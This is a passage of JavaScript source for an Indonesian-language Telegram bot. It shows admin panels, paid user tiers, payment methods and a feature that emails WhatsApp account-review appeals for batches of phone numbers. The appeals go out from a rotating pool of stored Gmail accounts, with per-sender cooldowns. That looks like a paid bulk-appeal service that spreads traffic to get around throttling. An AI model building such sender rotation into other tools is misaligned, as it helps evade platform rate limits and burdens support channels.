    if (!slot || slot < 1 || slot > 2) return ctx.reply(`⚠️ ${tb('Format')}: <code>/resetverify 1</code> ${tb('atau')} <code>/resetverify 2</code>`, { parse_mode: 'HTML' });
    const db = getDB();
    if (!Array.isArray(db.config.verification_group_ids)) db.config.verification_group_ids = [];
    if (!Array.isArray(db.config.verification_links)) db.config.verification_links = [];
    const idx = slot - 1;
    if (!db.config.verification_group_ids[idx]) return ctx.reply(`ℹ️ ${tb('Slot')} ${slot} ${tb('sudah kosong.')}`, { parse_mode: 'HTML' });
    const oldId = db.config.verification_group_ids[idx];
    db.config.verification_group_ids.splice(idx, 1); db.config.verification_links.splice(idx, 1);
    db.config.verification_group_id = db.config.verification_group_ids[0] || null;
    db.config.verification_link = db.config.verification_links[0] || null;
    saveDB(db);
    ctx.reply(`✅ <b>${tb('SLOT')} ${slot} ${tb('DIKOSONGKAN')}</b>\n\n<blockquote>${tb('ID lama')}: <code>${oldId}</code></blockquote>`, { parse_mode: 'HTML' });
});

bot.command('resetallverify', async (ctx) => {
    if (!isOwner(ctx.from.id)) return ctx.reply(`❌ ${tb('Akses Ditolak.')}`);
    const db = getDB();
    db.config.verification_group_ids = []; db.config.verification_links = [];
    db.config.verification_group_id = null; db.config.verification_link = null;
    saveDB(db);
    ctx.reply(`✅ <b>${tb('SEMUA SLOT VERIFIKASI DIKOSONGKAN')}</b>\n\n<blockquote>${tb('Verifikasi grup telah dimatikan total.')}</blockquote>`, { parse_mode: 'HTML' });
});

bot.command('removebanner', async (ctx) => {
    if (!isOwner(ctx.from.id)) return ctx.reply(`❌ ${tb('Akses Ditolak.')}`);
    const db = getDB();
    if (!db.config) db.config = {};
    delete db.config.menu_banner_file_id;
    if (!saveDB(db)) return ctx.reply('❌ Gagal menghapus banner.');
    return ctx.reply('✅ Banner menu berhasil dihapus. Menu akan kembali ditampilkan sebagai teks biasa.');
});

bot.command('welcomebot', async (ctx) => {
    if (!isOwner(ctx.from.id)) return ctx.reply(`❌ ${tb('Akses Ditolak.')}`);
    const db = getDB();
    const status = db.config.welcome_enabled ? `🟢 ON` : `🔴 OFF`;
    await ctx.reply(`<b>👋 ${tb('PENGATURAN WELCOME')}</b>\n\n<blockquote>${tb('Status saat ini')}: <b>${status}</b>\n\n${tb('Jika di-ON-kan, bot akan otomatis mengirim pesan sambutan + foto ke setiap user baru yang join ke grup verifikasi.')}</blockquote>`, {
        parse_mode: 'HTML',
        ...Markup.inlineKeyboard([[Markup.button.callback("🟢 ON", "welcome_on"), Markup.button.callback("🔴 OFF", "welcome_off")]])
    });
});

bot.command('cancel', async (ctx) => {
    if (!isOwner(ctx.from.id)) return;
    delete ownerState[ctx.from.id]; delete tempProxyData[ctx.from.id];
    await ctx.reply(`✅ ${tb('Aksi dibatalkan.')}`, { parse_mode: 'HTML', ...Markup.inlineKeyboard([[Markup.button.callback(`🔙 ${tb('Kembali ke Panel')}`, "owner_back")]]) });
});

bot.action('welcome_on', async (ctx) => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx, `❌ ${tb('Akses Ditolak.')}`, { show_alert: true });
    const db = getDB(); db.config.welcome_enabled = true; saveDB(db);
    await safeAnswer(ctx, `✅ ${tb('Welcome diaktifkan!')}`);
    await safeEdit(ctx, `<b>👋 ${tb('PENGATURAN WELCOME')}</b>\n\n<blockquote>${tb('Status saat ini')}: <b>🟢 ON</b></blockquote>`, { parse_mode: 'HTML', ...Markup.inlineKeyboard([[Markup.button.callback("🟢 ON", "welcome_on"), Markup.button.callback("🔴 OFF", "welcome_off")]]) });
});

bot.action('welcome_off', async (ctx) => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx, `❌ ${tb('Akses Ditolak.')}`, { show_alert: true });
    const db = getDB(); db.config.welcome_enabled = false; saveDB(db);
    await safeAnswer(ctx, `❌ ${tb('Welcome dimatikan!')}`);
    await safeEdit(ctx, `<b>👋 ${tb('PENGATURAN WELCOME')}</b>\n\n<blockquote>${tb('Status saat ini')}: <b>🔴 OFF</b></blockquote>`, { parse_mode: 'HTML', ...Markup.inlineKeyboard([[Markup.button.callback("🟢 ON", "welcome_on"), Markup.button.callback("🔴 OFF", "welcome_off")]]) });
});

bot.action(/^email_method_(\d+)$/, async (ctx) => {
    const selectedTemplateIndex = Number(ctx.match[1]);
    const uid = String(ctx.from.id);
    const flow = bandingEmailState[uid];
    if (!flow || flow.step !== 'method' || !Array.isArray(flow.numbers) || !flow.numbers.length) return safeAnswer(ctx, 'Sesi sudah berakhir.', { show_alert: true });
    if (flow.sending) return safeAnswer(ctx, 'Email sedang diproses.', { show_alert: true });
    flow.sending = true;
    await ctx.deleteMessage().catch(err => {
        console.error('Gagal menghapus pesan metode:', err.message);
    });
    const db = getDB();
    const now = Date.now();
    db.config.email_user_last_sent = db.config.email_user_last_sent || {};
    const cooldown = 2 * 60 * 1000;
    const lastSent = Number(db.config.email_user_last_sent[uid] || 0);
    if (now - lastSent < cooldown) {
        flow.sending = false;
        const left = Math.ceil((cooldown - (now - lastSent)) / 60000);
        return safeAnswer(ctx, `Tunggu ${left} menit sebelum mengirim pengajuan berikutnya.`, { show_alert: true });
    }
    const senders = db.config.email_senders || [];
    const recipients = db.config.email_recipients || [];
    const templates = db.config.email_templates || [];
    if (!senders.length || !recipients.length || !templates.length) {
        flow.sending = false;
        return safeAnswer(ctx, 'Konfigurasi email belum lengkap. Hubungi admin.', { show_alert: true });
    }
    const lastUsed = db.config.email_sender_last_used || {};
    const eligible = senders.filter(email => {
        const sentAt = Number(lastUsed[email] || 0);
        return now - sentAt >= 5 * 60 * 1000;
    });
    if (!eligible.length) {
        flow.sending = false;
        return safeAnswer(ctx, 'Email pengirim sedang dalam jeda. Coba beberapa menit lagi.', { show_alert: true });
    }
    const sender = eligible[Math.floor(Math.random() * eligible.length)];
    const credential = (db.config.email_app_passwords || []).find(x => x.email === sender);
    if (!credential) {
        flow.sending = false;
        return safeAnswer(ctx, 'App Password pengirim belum dikonfigurasi. Hubungi admin.', { show_alert: true });
    }
    const template = templates[selectedTemplateIndex];
    if (!template || typeof template.body !== 'string') {
        flow.sending = false;
        return safeAnswer(ctx, 'Metode tidak valid. Silakan mulai ulang pengajuan.', { show_alert: true });
    }
    const daftarNomor = flow.numbers.map((item, index) => `${index + 1}. ${item.number}`).join('\n');
    const nomorSaja = flow.numbers.map(item => item.number).join('\n');
    const body = String(template.body || '')
        .replace(/\{daftar_nomor\}/gi, daftarNomor)
        .replace(/\{nomor\}/gi, nomorSaja);
    if (!body.trim()) {
        flow.sending = false;
        return safeAnswer(ctx, 'Template email kosong.', { show_alert: true });
    }
    try {
        const transporter = nodemailer.createTransport({
            host: 'smtp.gmail.com', port: 465, secure: true,
            auth: { user: sender, pass: dekripsiAppPassword(credential) },
            connectionTimeout: 20000, greetingTimeout: 20000, socketTimeout: 30000
        });
        await transporter.sendMail({
            from: sender,
            to: recipients.join(', '),
            subject: 'Permohonan Peninjauan Akun WhatsApp',
            text: body
        });
        db.config.email_sender_last_used = db.config.email_sender_last_used || {};
        db.config.email_sender_last_used[sender] = now;
        db.config.email_user_last_sent[uid] = now;
        db.config.email_send_history = Array.isArray(db.config.email_send_history) ? db.config.email_send_history : [];
        db.config.email_send_history.push({ userId: uid, numbers: flow.numbers.map(item => item.number), sender, recipients, sentAt: new Date(now).toISOString(), status: 'sent' });
        if (db.config.email_send_history.length > 500) db.config.email_send_history = db.config.email_send_history.slice(-500);
        saveDB(db);
        delete bandingEmailState[uid];
        await safeAnswer(ctx, 'Email berhasil dikirim.');
        await kirimNotifGrup(`📨 <b>EMAIL BANDING TERKIRIM</b>\n\n<blockquote>User: ${esc(ctx.from.first_name || 'User')}\nUser ID: <code>${uid}</code>\nJumlah nomor: <b>${flow.numbers.length}</b>\nMetode: Email\nStatus: Terkirim</blockquote>`);
        const daftarStatus = flow.numbers.map((item, index) => `${index + 1}. <code>${esc(item.number)}</code>`).join('\n');
        const statusAwal = `📨 <b>EMAIL BANDING TERKIRIM</b>\n\n<blockquote>Daftar nomor:\n${daftarStatus}\n\nJumlah: ${flow.numbers.length}\nStatus: Menunggu balasan\nPengirim: <code>Email Admin</code></blockquote>\n\nSatu email berisi seluruh nomor telah dikirim.`;
        const statusMsg = await ctx.reply(statusAwal, { parse_mode: 'HTML', ...MENU_UTAMA });
        const chatId = ctx.chat.id;
        const messageId = statusMsg.message_id;
        const nomorTerkirim = flow.numbers.map(item => item.number).join(', ');
        const updateStatus = setTimeout(async () => {
    const statusAkhir = `ℹ️ <b>STATUS PENGAJUAN</b>\n\n<blockquote>Nomor: <code>${esc(nomorTerkirim)}</code>\nStatus: Email telah dikirim; balasan WhatsApp belum diverifikasi.</blockquote>\n\nPeriksa kotak masuk email pengirim/tujuan untuk mengetahui balasan resmi. Bot tidak dapat memastikan akun telah dipulihkan hanya berdasarkan waktu.`;

    try {

        await ctx.telegram.deleteMessage(chatId, messageId);

        await ctx.telegram.sendMessage(chatId, statusAkhir, {
            parse_mode: 'HTML',
            ...MENU_UTAMA
        });

    } catch (err) {
        console.error('Gagal memperbarui status:', err.message);
    }
}, 60000);
        if (typeof updateStatus.unref === 'function') updateStatus.unref();
    } catch (err) {
        flow.sending = false;
        console.error('Pengiriman banding email gagal:', err.message);
        db.config.email_send_history = Array.isArray(db.config.email_send_history) ? db.config.email_send_history : [];
        db.config.email_send_history.push({ userId: uid, numbers: (flow.numbers || []).map(item => item.number), sender, sentAt: new Date().toISOString(), status: 'failed', error: String(err.message).slice(0, 180) });
        saveDB(db);
        await safeAnswer(ctx, 'Pengiriman gagal.', { show_alert: true });
        await ctx.reply('❌ Email gagal dikirim. Periksa konfigurasi SMTP/App Password atau hubungi admin. Pengajuan belum tercatat sebagai berhasil.', MENU_UTAMA);
    }
});

bot.action('email_draft_cancel', async (ctx) => {
    delete bandingEmailState[ctx.from.id];
    await safeAnswer(ctx, 'Dibatalkan.');
    await ctx.reply(tb('Proses banding email dibatalkan.'), MENU_UTAMA);
});

bot.action('email_draft_start', async (ctx) => {
    bandingEmailState[ctx.from.id] = { step: 'numbers' };
    await safeAnswer(ctx);
    await ctx.reply(`✉️ <b>${tb('BANDING VIA EMAIL')}</b>\n\n<blockquote>${tb('Kirim daftar nomor, satu nomor per baris. Keterangan tambahan seperti (Low) dan bulan/tahun boleh disertakan.') }\n\n<code>+9647511226005 (Low) · Mar 2019\n+9647504976688 (Low) · Jun 2019</code>\n\n${tb('Maksimal 10 nomor dalam satu pengajuan. Setelah itu pilih metode; semua nomor dikirim dalam satu email.')}</blockquote>`, { parse_mode: 'HTML', ...MENU_CANCEL_ONLY });
});

function validasiAlamatEmail(value) {
    return /^[^\s@]+@[^\s@]+\.[^\s@]{2,}$/.test(String(value || '').trim());
}
function tampilkanDaftarEmail(items) {
    if (!items.length) return '<blockquote>Belum ada alamat tersimpan.</blockquote>';
    return items.map((v, i) => `<blockquote>${i + 1}. <code>${esc(v)}</code></blockquote>`).join('\n');
}
bot.action('owner_email_management', async (ctx) => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx, 'Akses ditolak.', { show_alert: true });
    const db = getDB();
    await safeAnswer(ctx);
    await safeEdit(ctx, `<b>📧 ${tb('MANAJEMEN EMAIL')}</b>\n\n<blockquote>${tb('Email pengirim')}: ${db.config.email_senders.length}\n${tb('Email tujuan')}: ${db.config.email_recipients.length}\n${tb('Password App tersimpan')}: ${(db.config.email_app_passwords || []).length} akun</blockquote>`, {
        parse_mode: 'HTML',
        ...Markup.inlineKeyboard([
            [Markup.button.callback('➕ Tambahkan Email Pengirim', 'owner_email_sender_add')],
            [Markup.button.callback('📋 Daftar Email Pengirim', 'owner_email_sender_list')],
            [Markup.button.callback('➕ Tambahkan Email Tujuan', 'owner_email_recipient_add')],
            [Markup.button.callback('📋 Daftar Email Tujuan', 'owner_email_recipient_list')],
            [Markup.button.callback('➕ Tambahkan App Password', 'owner_email_app_password_add')],
            [Markup.button.callback('🔐 Status App Password', 'owner_email_app_password')],
            [Markup.button.callback('🔙 Kembali', 'owner_back')]
        ])
    });
});
bot.action('owner_email_sender_add', async (ctx) => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx, 'Akses ditolak.', { show_alert: true });
    ownerState[ctx.from.id] = 'EMAIL_SENDER_ADD';
    await safeAnswer(ctx);
    await ctx.reply('Kirim alamat email pengirim yang ingin disimpan. Ketik batal untuk membatalkan.', MENU_CANCEL_ONLY);
});
bot.action('owner_email_recipient_add', async (ctx) => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx, 'Akses ditolak.', { show_alert: true });
    ownerState[ctx.from.id] = 'EMAIL_RECIPIENT_ADD';
    await safeAnswer(ctx);
    await ctx.reply('Kirim alamat email tujuan yang ingin disimpan. Ketik batal untuk membatalkan.', MENU_CANCEL_ONLY);
});
bot.action('owner_email_sender_list', async (ctx) => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx, 'Akses ditolak.', { show_alert: true });
    const db = getDB(); await safeAnswer(ctx);
    await safeEdit(ctx, `<b>📋 DAFTAR EMAIL PENGIRIM (${db.config.email_senders.length})</b>\n\n${tampilkanDaftarEmail(db.config.email_senders)}`, { parse_mode: 'HTML', ...Markup.inlineKeyboard([[Markup.button.callback('🔙 Kembali', 'owner_email_management')]]) });
});
bot.action('owner_email_recipient_list', async (ctx) => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx, 'Akses ditolak.', { show_alert: true });
    const db = getDB(); await safeAnswer(ctx);
    await safeEdit(ctx, `<b>📋 DAFTAR EMAIL TUJUAN (${db.config.email_recipients.length})</b>\n\n${tampilkanDaftarEmail(db.config.email_recipients)}`, { parse_mode: 'HTML', ...Markup.inlineKeyboard([[Markup.button.callback('🔙 Kembali', 'owner_email_management')]]) });
});
bot.action('owner_email_app_password_add', async (ctx) => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx, 'Akses ditolak.', { show_alert: true });
    const db = getDB();
    if (!db.config.email_senders.length) return safeAnswer(ctx, 'Tambahkan email pengirim terlebih dahulu.', { show_alert: true });
    ownerState[ctx.from.id] = 'EMAIL_APP_PASSWORD_EMAIL';
    await safeAnswer(ctx);
    await ctx.reply('Kirim alamat email pengirim yang akan dipasangkan dengan App Password. Email harus sudah terdaftar di daftar pengirim. Ketik batal untuk membatalkan.', MENU_CANCEL_ONLY);
});
bot.action('owner_email_app_password', async (ctx) => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx, 'Akses ditolak.', { show_alert: true });
    const db = getDB();
    const daftar = (db.config.email_app_passwords || []).map((item, i) => `${i + 1}. <code>${esc(item.email)}</code> — 🟢 tersimpan`).join('\n') || 'Belum ada App Password tersimpan.';
    await safeAnswer(ctx);
    await safeEdit(ctx, `<b>🔐 STATUS APP PASSWORD</b>\n\n<blockquote>${daftar}\n\nPassword disimpan terenkripsi di database.json. Kunci enkripsinya berada di file terpisah <code>email_app_secret.key</code>. Jangan hapus atau bagikan file kunci tersebut. Pesan berisi password akan coba dihapus setelah diterima bot.</blockquote>`, { parse_mode: 'HTML', ...Markup.inlineKeyboard([[Markup.button.callback('➕ Tambahkan App Password', 'owner_email_app_password_add')], [Markup.button.callback('🔄 Periksa Status', 'owner_email_app_password')], [Markup.button.callback('🔙 Kembali', 'owner_email_management')]]) });
});

bot.action('owner_email_templates', async (ctx) => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx, 'Akses ditolak.', { show_alert: true });
    const db = getDB();
    const rows = (db.config.email_templates || []).map((t, i) => [Markup.button.callback(`📄 ${t.name}`, `owner_email_tpl_view_${i}`)]);
    rows.push([Markup.button.callback('➕ Tambah Template', 'owner_email_tpl_add')]);
    rows.push([Markup.button.callback('🔙 Kembali', 'owner_back')]);
    await safeAnswer(ctx);
    await safeEdit(ctx, `<b>✉️ ${tb('MANAJEMEN TEMPLATE EMAIL')}</b>\n\n<blockquote>${tb('Pilih template untuk melihat isi, atau tambahkan template baru.')}</blockquote>`, { parse_mode: 'HTML', ...Markup.inlineKeyboard(rows) });
});

bot.action(/^owner_email_tpl_view_(\d+)$/, async (ctx) => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx, 'Akses ditolak.', { show_alert: true });
    const db = getDB(); const i = Number(ctx.match[1]); const tpl = (db.config.email_templates || [])[i];
    if (!tpl) return safeAnswer(ctx, 'Template tidak ditemukan.', { show_alert: true });
    await safeAnswer(ctx);
    await safeEdit(ctx, `<b>📄 ${esc(tpl.name)}</b>\n\n<blockquote>${esc(tpl.body).replace(/\n/g, '\n')}</blockquote>\n\n${tb('Placeholder yang tersedia')}: <code>{nomor}</code>`, { parse_mode: 'HTML', ...Markup.inlineKeyboard([[Markup.button.callback('🔙 Daftar Template', 'owner_email_templates')]]) });
});

bot.action('owner_email_tpl_add', async (ctx) => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx, 'Akses ditolak.', { show_alert: true });
    ownerState[ctx.from.id] = 'EMAIL_TEMPLATE_NAME'; tempProxyData[ctx.from.id] = {};
    await safeAnswer(ctx);
    await ctx.reply(`➕ <b>${tb('TAMBAH TEMPLATE')}</b>\n\n${tb('Kirim nama template, contoh: Metode 3.')}\n${tb('Ketik batal untuk membatalkan.')}`, { parse_mode: 'HTML' });
});

bot.action('owner_admin_management', async (ctx) => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx, 'Akses ditolak.', { show_alert: true });
    const db = getDB();
    if (!Array.isArray(db.config.admin_ids)) db.config.admin_ids = [];
    const adminList = db.config.admin_ids.map((id, i) =>
        `${i + 1}. <code>${esc(id)}</code>`
    ).join('\\n') || 'Belum ada admin tambahan.';
    const buttons = [];
    if (isSuperOwner(ctx.from.id)) {
        buttons.push([Markup.button.callback('➕ Add Admin', 'owner_admin_add')]);
        db.config.admin_ids.forEach((id) => {
            buttons.push([Markup.button.callback(`🗑 Hapus ${String(id).slice(0, 18)}`, `owner_admin_remove_${id}`)]);
        });
    }
    buttons.push([Markup.button.callback('🔙 Kembali ke Panel', 'owner_back')]);
    await safeAnswer(ctx);
    await safeEdit(ctx,
        `<b>👥 MANAJEMEN ADMIN</b>\\n\\n<blockquote>Owner Utama: <b>${OWNER_IDS.length}</b>\\nAdmin tambahan: <b>${db.config.admin_ids.length}</b>\\n\\n${adminList}</blockquote>` +
        (isSuperOwner(ctx.from.id) ? '\\nHanya Owner Utama yang dapat menambah atau menghapus admin.' : '\\nAnda memiliki akses admin, tetapi tidak dapat mengelola daftar admin.'),
        { parse_mode: 'HTML', ...Markup.inlineKeyboard(buttons) }
    );
});

bot.action('owner_admin_add', async (ctx) => {
    if (!isSuperOwner(ctx.from.id)) return safeAnswer(ctx, 'Hanya Owner Utama yang dapat menambahkan admin.', { show_alert: true });
    ownerState[ctx.from.id] = 'ADMIN_ADD';
    await safeAnswer(ctx);
    await ctx.reply('Kirim User ID Telegram admin yang ingin ditambahkan (angka saja). User dapat mengetahui ID dengan bot /cekid atau bot info ID. Ketik batal untuk membatalkan.', MENU_CANCEL_ONLY);
});

bot.action(/^owner_admin_remove_(\\d+)$/, async (ctx) => {
    if (!isSuperOwner(ctx.from.id)) return safeAnswer(ctx, 'Hanya Owner Utama yang dapat menghapus admin.', { show_alert: true });
    const targetId = String(ctx.match[1]);
    const db = getDB();
    if (!Array.isArray(db.config.admin_ids)) db.config.admin_ids = [];
    const index = db.config.admin_ids.map(String).indexOf(targetId);
    if (index < 0) return safeAnswer(ctx, 'Admin tidak ditemukan.', { show_alert: true });
    db.config.admin_ids.splice(index, 1);
    if (db.users[targetId] && db.users[targetId].tier === 'ADMIN') {
        db.users[targetId].tier = 'FREE';
        db.users[targetId].expiredAt = null;
    }
    if (!saveDB(db)) return safeAnswer(ctx, 'Gagal menyimpan perubahan.', { show_alert: true });
    await safeAnswer(ctx, 'Admin berhasil dihapus.');
    await safeEdit(ctx, '<b>✅ Admin berhasil dihapus.</b>', {
        parse_mode: 'HTML',
        ...Markup.inlineKeyboard([[Markup.button.callback('👥 Kembali ke Manajemen Admin', 'owner_admin_management')]])
    });
    bot.telegram.sendMessage(targetId, 'ℹ️ Akses admin bot Anda telah dicabut.').catch(() => {});
});

const renderTierMenu = async (ctx) => {
    const db = getDB();
    const tiers = db.config.tiers || {};
    const tierLines = Object.entries(tiers).map(([name, cfg]) => `${name}: max ${cfg.maxBatch ?? '-'} · jeda ${cfg.cooldownSeconds ?? 0}s`).join('\n');
    const payLines = (db.config.payment_methods || []).map((m, i) => `${i+1}. ${esc(m.name)} — ${esc(m.detail)}`).join('\n') || 'Belum ada metode pembayaran.';
    const freeLimitStatus = db.config.freeDailyLimitEnabled ? `AKTIF (${Number(db.config.freeDailyLimit || 0)} nomor/hari)` : 'NONAKTIF (unlimited)';
    const upgradeStatus = db.config.upgradeEnabled ? 'TERBUKA' : 'DITUTUP';
    await safeEdit(ctx, `<b>💎 MANAJEMEN TIER & USER</b>\n\n<blockquote><b>Limit harian FREE:</b> ${freeLimitStatus}\n<b>Upgrade tier:</b> ${upgradeStatus}\n\n<b>Tier & batas</b>\n${tierLines}\n\n<b>Metode pembayaran</b>\n${payLines}</blockquote>`, { parse_mode:'HTML', ...Markup.inlineKeyboard([
        [Markup.button.callback(db.config.freeDailyLimitEnabled ? '🔴 Nonaktifkan Limit FREE' : '🟢 Aktifkan Limit FREE','owner_free_limit_toggle')],
        [Markup.button.callback('🔢 Atur Limit Harian FREE','owner_free_limit_set')],
        [Markup.button.callback(db.config.upgradeEnabled ? '🔒 Tutup Upgrade Tier' : '🔓 Buka Upgrade Tier','owner_upgrade_toggle')],
        [Markup.button.callback('⬆️ Upgrade Tier User','owner_tier_upgrade')],
        [Markup.button.callback('🚫 Ban / Unban User','owner_user_ban')],
        [Markup.button.callback('📋 List User','owner_user_list')],
        [Markup.button.callback('⚙️ Atur Max Batch & Jeda','owner_tier_limits')],
        [Markup.button.callback('💰 Ubah Harga Upgrade','owner_tier_price')],
        [Markup.button.callback('➕ Tambah Tier Baru','owner_tier_add')],
        [Markup.button.callback('💳 Tambah Metode Pembayaran','owner_payment_add')],
        [Markup.button.callback('🗑 Hapus Metode Pembayaran','owner_payment_remove')],
        [Markup.button.callback('🔙 Kembali ke Panel','owner_back')]
    ]) });
};

bot.action('owner_tier_menu', async ctx => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx,'Akses ditolak.',{show_alert:true});
    await safeAnswer(ctx); await renderTierMenu(ctx);
});

bot.action('owner_free_limit_toggle', async ctx => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx,'Akses ditolak.',{show_alert:true});
    const db=getDB(); db.config.freeDailyLimitEnabled=!db.config.freeDailyLimitEnabled; saveDB(db);
    await safeAnswer(ctx, db.config.freeDailyLimitEnabled ? 'Limit harian FREE diaktifkan.' : 'Limit harian FREE dinonaktifkan.');
    await renderTierMenu(ctx);
});
bot.action('owner_free_limit_set', async ctx => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx,'Akses ditolak.',{show_alert:true});
    ownerState[ctx.from.id]='FREE_LIMIT_SET'; await safeAnswer(ctx);
    await ctx.reply('Kirim jumlah limit harian FREE dalam angka. Contoh: 20. Kirim 0 jika ingin tanpa batas (limit otomatis nonaktif).');
});
bot.action('owner_upgrade_toggle', async ctx => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx,'Akses ditolak.',{show_alert:true});
    const db=getDB(); db.config.upgradeEnabled=!db.config.upgradeEnabled; saveDB(db);
    await safeAnswer(ctx, db.config.upgradeEnabled ? 'Fitur upgrade tier dibuka.' : 'Fitur upgrade tier ditutup.');
    await renderTierMenu(ctx);
});

bot.action('owner_tier_upgrade', async ctx => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx,'Akses ditolak.',{show_alert:true});
    ownerState[ctx.from.id]='TIER_UPGRADE'; await safeAnswer(ctx);
    await ctx.reply('Kirim format: USER_ID, TIER, DURASI_HARI\nContoh: 123456789, VIP, 30\nGunakan 0 untuk masa aktif permanen. Ketik batal untuk membatalkan.');
});
bot.action('owner_user_ban', async ctx => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx,'Akses ditolak.',{show_alert:true});
    ownerState[ctx.from.id]='USER_BAN'; await safeAnswer(ctx);
    await ctx.reply('Kirim: USER_ID, ban atau USER_ID, unban\nContoh: 123456789, ban');
});
bot.action('owner_tier_limits', async ctx => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx,'Akses ditolak.',{show_alert:true});
    ownerState[ctx.from.id]='TIER_LIMITS'; await safeAnswer(ctx);
    await ctx.reply('Kirim: TIER, MAX_BATCH, JEDA_DETEKSI_DETIK\nContoh: VIP, 100, 30');
});
bot.action('owner_tier_price', async ctx => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx,'Akses ditolak.',{show_alert:true});
    ownerState[ctx.from.id]='TIER_PRICE'; await safeAnswer(ctx);
    await ctx.reply('Kirim: TIER, DURASI_HARI, HARGA_RUPIAH\nContoh: VIP, 30, 50000');
});
bot.action('owner_tier_add', async ctx => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx,'Akses ditolak.',{show_alert:true});
    ownerState[ctx.from.id]='TIER_ADD'; await safeAnswer(ctx);
    await ctx.reply('Kirim: NAMA_TIER, MAX_BATCH, JEDA_DETIK\nContoh: PREMIUM, 200, 15');
});
bot.action('owner_payment_add', async ctx => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx,'Akses ditolak.',{show_alert:true});
    ownerState[ctx.from.id]='PAYMENT_ADD'; await safeAnswer(ctx);
    await ctx.reply('Kirim: NAMA_METODE, DETAIL_PEMBAYARAN\nContoh: DANA, 081234567890 a.n. Nama Pemilik\nUntuk QRIS, kirim nama dan keterangan; gambar QR dapat dikirim setelah metode tersimpan.');
});
bot.action('owner_payment_remove', async ctx => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx,'Akses ditolak.',{show_alert:true});
    const db=getDB(); const methods=db.config.payment_methods||[];
    const rows=methods.map((m,i)=>[Markup.button.callback(`🗑 ${m.name}`,`owner_payment_del_${i}`)]);
    rows.push([Markup.button.callback('🔙 Kembali','owner_tier_menu')]);
    await safeAnswer(ctx); await safeEdit(ctx,'<b>HAPUS METODE PEMBAYARAN</b>',{parse_mode:'HTML',...Markup.inlineKeyboard(rows)});
});
bot.action(/^owner_payment_del_(\d+)$/, async ctx => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx,'Akses ditolak.',{show_alert:true});
    const db=getDB(), i=Number(ctx.match[1]);
    if (!db.config.payment_methods[i]) return safeAnswer(ctx,'Metode tidak ditemukan.',{show_alert:true});
    db.config.payment_methods.splice(i,1); saveDB(db); await safeAnswer(ctx,'Metode dihapus.'); await renderTierMenu(ctx);
});
bot.action('owner_user_list', async ctx => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx,'Akses ditolak.',{show_alert:true});
    const db=getDB(); const users=Object.entries(db.users||{});
    const page=0, size=20; const lines=users.slice(page*size,(page+1)*size).map(([id,u],i)=>`${i+1}. <code>${esc(id)}</code> · ${esc(u.name||'User')} · <b>${esc(u.tier||'FREE')}</b>${u.banned?' · 🚫 BAN':''}${u.expiredAt?' · '+esc(new Date(u.expiredAt).toLocaleDateString('id-ID')):''}`).join('\n') || 'Belum ada user.';
    await safeAnswer(ctx); await safeEdit(ctx,`<b>📋 LIST USER (${users.length})</b>\n\n<blockquote>${lines}</blockquote>`,{parse_mode:'HTML',...Markup.inlineKeyboard([[Markup.button.callback('🔄 Refresh','owner_user_list')],[Markup.button.callback('🔙 Kembali','owner_tier_menu')]])});
});

bot.action('owner_restart_confirm', async (ctx) => {
    if (!isOwner(ctx.from.id)) {
        return safeAnswer(ctx, `❌ ${tb('Akses Ditolak.')}`, { show_alert: true });
    }

    if (activeDetectionRuns.size > 0) {
        return safeAnswer(
            ctx,
            `⚠️ ${tb('Tidak bisa restart saat deteksi masih berjalan.')}`,
            { show_alert: true }
        );
    }

    await safeAnswer(ctx);
    await safeEdit(
        ctx,
        `<b>🔄 ${tb('KONFIRMASI RESTART BOT')}</b>\n\n<blockquote>${tb('Bot akan dimatikan dan dijalankan kembali oleh process manager/server. Pastikan tidak ada proses penting yang berjalan.')}</blockquote>`,
        {
            parse_mode: 'HTML',
            ...Markup.inlineKeyboard([
                [Markup.button.callback(`✅ ${tb('Ya, Restart')}`, 'owner_restart_now')],
                [Markup.button.callback(`❌ ${tb('Batal')}`, 'owner_restart_cancel')]
            ])
        }
    );
});

bot.action('owner_restart_cancel', async (ctx) => {
    if (!isOwner(ctx.from.id)) {
        return safeAnswer(ctx, `❌ ${tb('Akses Ditolak.')}`, { show_alert: true });
    }
    await safeAnswer(ctx, `✅ ${tb('Restart dibatalkan.')}`);
    await safeEdit(
        ctx,
        `<b>🔄 ${tb('RESTART DIBATALKAN')}</b>`,
        { parse_mode: 'HTML', ...Markup.inlineKeyboard([
            [Markup.button.callback(`🔙 ${tb('Kembali ke Panel')}`, 'owner_back')]
        ]) }
    );
});

bot.action('owner_restart_now', async (ctx) => {
    if (!isOwner(ctx.from.id)) {
        return safeAnswer(ctx, `❌ ${tb('Akses Ditolak.')}`, { show_alert: true });
    }

    if (activeDetectionRuns.size > 0) {
        return safeAnswer(
            ctx,
            `⚠️ ${tb('Deteksi sedang berjalan. Restart dibatalkan.')}`,
            { show_alert: true }
        );
    }

    await safeAnswer(ctx, `🔄 ${tb('Bot sedang dihentikan...')}`);
    await safeEdit(
        ctx,
        `<b>🔄 ${tb('BOT SEDANG RESTART')}</b>\n\n<blockquote>${tb('Data yang masuk antrean akan disimpan terlebih dahulu.')}</blockquote>`,
        { parse_mode: 'HTML' }
    );

    try {
        if (restartTimer) {
            clearTimeout(restartTimer);
            restartTimer = null;
        }
